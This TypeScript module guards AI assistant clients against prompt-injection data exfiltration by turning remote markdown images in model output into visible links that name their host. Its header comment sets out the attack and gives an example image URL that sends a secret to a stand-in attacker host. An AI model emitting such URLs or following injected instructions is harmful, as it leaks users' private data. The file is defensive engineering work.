/**
 * Markdown image exfiltration guard (prompt-injection containment).
 *
 * Every client auto-loads `![alt](https://…)` in assistant markdown (Swift
 * AsyncImage, Tauri <img>). An injected instruction can therefore leak data
 * with no tool call at all: `![x](https://attacker.example/?q=<secret>)` is a
 * GET the moment the answer renders — the lethal-trifecta exfil vector behind
 * the 2025–2026 agent incidents. Vendors closed it by not auto-rendering
 * remote images from model output; this does the same in ONE place for every
 * client: remote images become visible, click-to-open links that name their
 * host. Local / relative / data images (generated charts, artifacts) render.
 *
 * The scan is a hand-rolled CommonMark image reader (the runtime ships no
 * markdown parser): destinations are compared after entity / escape decoding,
 * labels may nest brackets and span lines, and definitions count inside
 * blockquotes and lists. The Mac client's looser pattern runs as a second pass.
 *
 * Code fences and inline code are left untouched.
 */

import { closesFence, parseFence, type FenceLine } from "../../utils/markdown-plain-text.js";
import { noteSuppressedError } from "../../utils/unknown-error.js";

/**
 * The Mac client's own image shape (`MarkdownParser.proseImageRegex`:
 * `!\[([^\]]*)\]\(([^)\s]+)(?:\s+"[^"]*")?\)`): it accepts shapes CommonMark does
 * not (a bare `[` in the alt, a newline in it), so it runs as a second pass after
 * the CommonMark-shaped scan. Hand-scanned with monotone "next delimiter" caches so
 * a run of unclosed `![` stays linear.
 */
function macImages(
  segment: string,
  replace: (match: string, alt: string, url: string) => string
): string {
  const nextBracket = forwardFinder(segment, (i) => segment[i] === "]");
  const nextUrlStop = forwardFinder(segment, (i) => segment[i] === ")" || /\s/.test(segment[i]!));
  const nextQuote = forwardFinder(segment, (i) => segment[i] === '"');
  const skipSpace = whitespaceSkipper(segment);
  let out = "";
  let cursor = 0;
  for (let at = segment.indexOf("!["); at >= 0; at = segment.indexOf("![", at + 1)) {
    if (at < cursor) continue;
    const close = nextBracket(at + 2);
    if (close < 0) break;
    if (segment[close + 1] !== "(") continue;
    const urlStart = close + 2;
    const urlEnd = nextUrlStop(urlStart);
    if (urlEnd <= urlStart) continue;
    let end = -1;
    if (segment[urlEnd] === ")") end = urlEnd + 1;
    else {
      const i = skipSpace(urlEnd);
      if (segment[i] === '"') {
        const quote = nextQuote(i + 1);
        if (quote >= 0 && segment[quote + 1] === ")") end = quote + 2;
      }
    }
    if (end < 0) continue;
    out +=
      segment.slice(cursor, at) +
      replace(
        segment.slice(at, end),
        segment.slice(at + 2, close),
        segment.slice(urlStart, urlEnd)
      );
    cursor = end;
    at = end - 1;
  }
  return out + segment.slice(cursor);
}
/** A reference definition, also inside blockquotes and list items. */
const REFERENCE_DEFINITION_RE =
  /^(?:[ \t]{0,3}(?:>[ \t]?|[-*+][ \t]+|\d{1,9}[.)][ \t]+))*[ \t]{0,3}\[([^\]\n]+)\]:\s*<?([^\s>]+)>?/gm;
const NAMED_ENTITIES: Readonly<Record<string, string>> = {
  colon: ":",
  sol: "/",
  amp: "&",
  period: ".",
  lpar: "(",
  rpar: ")",
  quest: "?",
  num: "#",
  equals: "=",
  commat: "@",
  percnt: "%",
  lt: "<",
  gt: ">",
  quot: '"',
  Tab: "",
  NewLine: ""
};

/** What a URL parser sees: entities and backslash escapes resolved, whitespace and controls dropped. */
function decodeDestination(raw: string): string {
  return raw
    .replace(/\\([!-/:-@[-`{-~])/g, "$1")
    .replace(/&(?:#(\d{1,7})|#[xX]([0-9a-fA-F]{1,6})|([A-Za-z]+));/g, (match, dec, hex, name) => {
      if (name) return NAMED_ENTITIES[name as string] ?? "\uFFFF";
      const code = dec ? Number(dec) : parseInt(hex as string, 16);
      return code > 0 && code <= 0x10ffff ? String.fromCodePoint(code) : "\uFFFF";
    })
    .replace(/[\s\u0000-\u001f\u007f]/g, "");
}

/** Remote unless it is a relative path or a local scheme; an undecodable entity fails closed. */
function isRemoteDestination(raw: string): boolean {
  const url = decodeDestination(raw);
  if (url.includes("\uFFFF") || url.startsWith("//")) return true;
  const scheme = /^([A-Za-z][A-Za-z0-9+.-]+):/.exec(url)?.[1]?.toLowerCase();
  return scheme !== undefined && scheme !== "file" && scheme !== "data";
}

function hostOf(raw: string): string {
  const url = decodeDestination(raw);
  try {
    return new URL(url.startsWith("//") ? `https:${url}` : url).hostname || "remote";
  } catch (error) {
    noteSuppressedError("remote-image-exfil-guard.hostOf", error, "probe");
    return "remote";
  }
}

const plainAlt = (alt: string): string => alt.replace(/[[\]]/g, "").replace(/\s+/g, " ").trim();

function linkLabel(alt: string, url: string): string {
  return `🖼 ${plainAlt(alt) || "image"} (${hostOf(url)})`;
}

const normalizeLabel = (label: string): string => label.trim().replace(/\s+/g, " ").toLowerCase();

/**
 * For every `[` of `text` the index of its closing `]` (honouring escapes and
 * nesting), -1 when none: one pass, so a run of unclosed `![` stays linear.
 */
function bracketPairs(text: string): Int32Array {
  const pairs = new Int32Array(text.length).fill(-1);
  const stack: number[] = [];
  for (let i = 0; i < text.length; i++) {
    const ch = text[i];
    if (ch === "\\") i++;
    else if (ch === "[") stack.push(i);
    else if (ch === "]") {
      const open = stack.pop();
      if (open !== undefined) pairs[open] = i;
    }
  }
  return pairs;
}

/**
 * The first index at or after `from` where `test` holds, -1 when none. Queries
 * that move forward share one scan: the last answer is reused while it lies ahead.
 */
function forwardFinder(text: string, test: (index: number) => boolean): (from: number) => number {
  let asked = Infinity;
  let found = -2;
  return (from) => {
    if (found !== -2 && from >= asked && (found === -1 || from <= found)) return found;
    let i = from;
    while (i < text.length && !test(i)) i++;
    asked = from;
    found = i < text.length ? i : -1;
    return found;
  };
}

/** The end of the white-space run that holds `from` (`from` itself when it is not white space). */
function whitespaceSkipper(text: string): (from: number) => number {
  let runFrom = -1;
  let runTo = -1;
  return (from) => {
    if (from >= runFrom && from < runTo) return runTo;
    let i = from;
    while (/\s/.test(text[i] ?? "")) i++;
    if (i > from) {
      runFrom = from;
      runTo = i;
    }
    return i;
  };
}

interface InlineTail {
  raw: string;
  angle: boolean;
  end: number;
}

const TITLE_RE = /(?:"(?:[^"\\]|\\.)*"|'(?:[^'\\]|\\.)*'|\((?:[^()\\]|\\.)*\))/sy;

/** Reads `(dest "title")` of one segment; its caches make repeated candidates cost one scan. */
function inlineTailReader(text: string): (open: number) => InlineTail | null {
  const skipSpace = whitespaceSkipper(text);
  const nextAngleClose = forwardFinder(text, (i) => text[i] === ">" && text[i - 1] !== "\\");
  const nextStop = forwardFinder(text, (i) => text[i] === ")" || /\s/.test(text[i]!));
  return (open) => {
    let i = skipSpace(open + 1);
    const angle = text[i] === "<";
    let raw = "";
    if (angle) {
      const close = nextAngleClose(i + 1);
      if (close < 0) return null;
      raw = text.slice(i + 1, close);
      i = close + 1;
    } else {
      if (nextStop(i) < 0) return null;
      let depth = 0;
      const from = i;
      for (; i < text.length && !/\s/.test(text[i]!); i++) {
        if (text[i] === "\\") i++;
        else if (text[i] === "(") depth++;
        else if (text[i] === ")" && depth-- === 0) break;
      }
      raw = text.slice(from, i);
    }
    i = skipSpace(i);
    TITLE_RE.lastIndex = i;
    const title = TITLE_RE.exec(text);
    if (title) i += title[0].length;
    i = skipSpace(i);
    return text[i] === ")" ? { raw, angle, end: i + 1 } : null;
  };
}

/** Every CommonMark image form (inline, full / collapsed / shortcut reference) with a remote target becomes a link. */
function rewriteMarkdownImages(segment: string, remoteLabels: ReadonlySet<string>): string {
  const pairs = bracketPairs(segment);
  const inlineTail = inlineTailReader(segment);
  let out = "";
  let cursor = 0;
  for (let at = segment.indexOf("![", 0); at >= 0; at = segment.indexOf("![", at + 1)) {
    if (at < cursor) continue;
    const labelEnd = pairs[at + 1]!;
    if (labelEnd < 0) continue;
    const alt = segment.slice(at + 2, labelEnd);
    let replacement: string | null = null;
    let end = labelEnd + 1;
    if (segment[end] === "(") {
      const tail = inlineTail(end);
      if (tail && isRemoteDestination(tail.raw)) {
        const target = tail.angle ? `<${tail.raw}>` : tail.raw;
        replacement = `[${linkLabel(alt, tail.raw)}](${target})`;
        end = tail.end;
      }
    } else {
      const ref = segment[end] === "[" ? pairs[end]! : -1;
      const label = ref > end ? segment.slice(end + 1, ref) : "";
      const key = normalizeLabel(label || alt);
      if (remoteLabels.has(key)) {
        replacement = `[🖼 ${plainAlt(alt) || "image"}][${plainAlt(label || alt)}]`;
        if (ref > end) end = ref + 1;
      }
    }
    if (replacement === null) continue;
    out += segment.slice(cursor, at) + replacement;
    cursor = end;
    at = end - 1;
  }
  return out + segment.slice(cursor);
}

function neutralizeSegment(segment: string, remoteLabels: ReadonlySet<string>): string {
  return macImages(rewriteMarkdownImages(segment, remoteLabels), (match, alt, url) =>
    isRemoteDestination(url) ? `[${linkLabel(alt, url)}](${url})` : match
  );
}

interface Span {
  start: number;
  end: number;
}

/**
 * The code spans of one line. A span ends at the next backtick run of its
 * opener's length. `unpaired` holds the run lengths earlier lines of the
 * paragraph left open: a run that may close one of those opens nothing.
 */
function inlineCodeSpans(line: string, offset: number, unpaired: Set<number>): Span[] {
  const runs = [...line.matchAll(/`+/g)];
  const byLength = new Map<number, number[]>();
  runs.forEach((run, i) => {
    const same = byLength.get(run[0].length);
    if (same) same.push(i);
    else byLength.set(run[0].length, [i]);
  });
  const passed = new Map<number, number>();
  const spans: Span[] = [];
  let backslashes = 0;
  for (let i = 0; i < runs.length; i++) {
    const { 0: run, index } = runs[i]!;
    if (unpaired.delete(run.length)) continue;
    backslashes = 0;
    while (line[index - backslashes - 1] === "\\") backslashes++;
    const escaped = backslashes % 2;
    const length = run.length - escaped;
    if (length === 0) continue;
    const candidates = byLength.get(length) ?? [];
    let next = passed.get(length) ?? 0;
    while (next < candidates.length && candidates[next]! <= i) next++;
    passed.set(length, next);
    const closer = candidates[next];
    if (closer === undefined) {
      unpaired.add(length);
      continue;
    }
    spans.push({ start: offset + index + escaped, end: offset + runs[closer]!.index + length });
    i = closer;
  }
  return spans;
}

/**
 * The spans of `text` that every Markdown renderer shows as code. Where that is
 * in doubt the text counts as prose, so an image there is still rewritten; this
 * is stricter than the dialect plane's reading of quoted markup.
 */
function codeSpans(text: string): Span[] {
  const spans: Span[] = [];
  const unpaired = new Set<number>();
  let fence: { line: FenceLine; start: number; indent: number } | undefined;
  let at = 0;
  for (const raw of text.split("\n")) {
    const start = at;
    at += raw.length + 1;
    const line = raw.endsWith("\r") ? raw.slice(0, -1) : raw;
    const indent = /^ */.exec(line)![0].length;
    if (fence) {
      if (closesFence(line, fence.line)) {
        spans.push({ start: fence.start, end: start + raw.length });
        fence = undefined;
      } else if (line.trim() !== "" && indent < fence.indent) {
        // The fence may belong to a list item that this line leaves: which
        // later run opens or closes code is no longer certain.
        return [...spans, { start: fence.start, end: start }];
      }
      continue;
    }
    const opener = parseFence(line);
    if (opener) fence = { line: opener, start, indent };
    if (opener || line.trim() === "") unpaired.clear();
    else spans.push(...inlineCodeSpans(line, start, unpaired));
  }
  if (fence) spans.push({ start: fence.start, end: text.length });
  return spans;
}

/** What an image or its destination is built from, and the stand-ins used inside code. */
const CODE_MARKS = "[]()<>";
const STAND_INS = "\uFDD8\uFDD9\uFDDA\uFDDB\uFDDC\uFDDD";
const STAND_IN_RE = /[\uFDD8-\uFDDD]/g;

/** `text` with no image syntax left inside its code, one character for one. */
function hideCode(text: string): string {
  let out = "";
  let cursor = 0;
  for (const { start, end } of codeSpans(text)) {
    const code = text.slice(start, end);
    out += text.slice(cursor, start);
    out += code.replace(/[[\]()<>]/g, (mark) => STAND_INS[CODE_MARKS.indexOf(mark)]!);
    cursor = end;
  }
  return out + text.slice(cursor);
}

export function neutralizeRemoteMarkdownImages(text: string): string {
  if (!text || !text.includes("![")) return text;
  const remoteReferences = new Set<string>();
  for (const match of text.matchAll(REFERENCE_DEFINITION_RE)) {
    if (isRemoteDestination(match[2] ?? "")) remoteReferences.add(normalizeLabel(match[1] ?? ""));
  }
  // Code is hidden, not cut out: an image may carry code in its alt text.
  const hidden = hideCode(text.replace(STAND_IN_RE, "\uFFFD"));
  return neutralizeSegment(hidden, remoteReferences).replace(
    STAND_IN_RE,
    (standIn) => CODE_MARKS[STAND_INS.indexOf(standIn)]!
  );
}
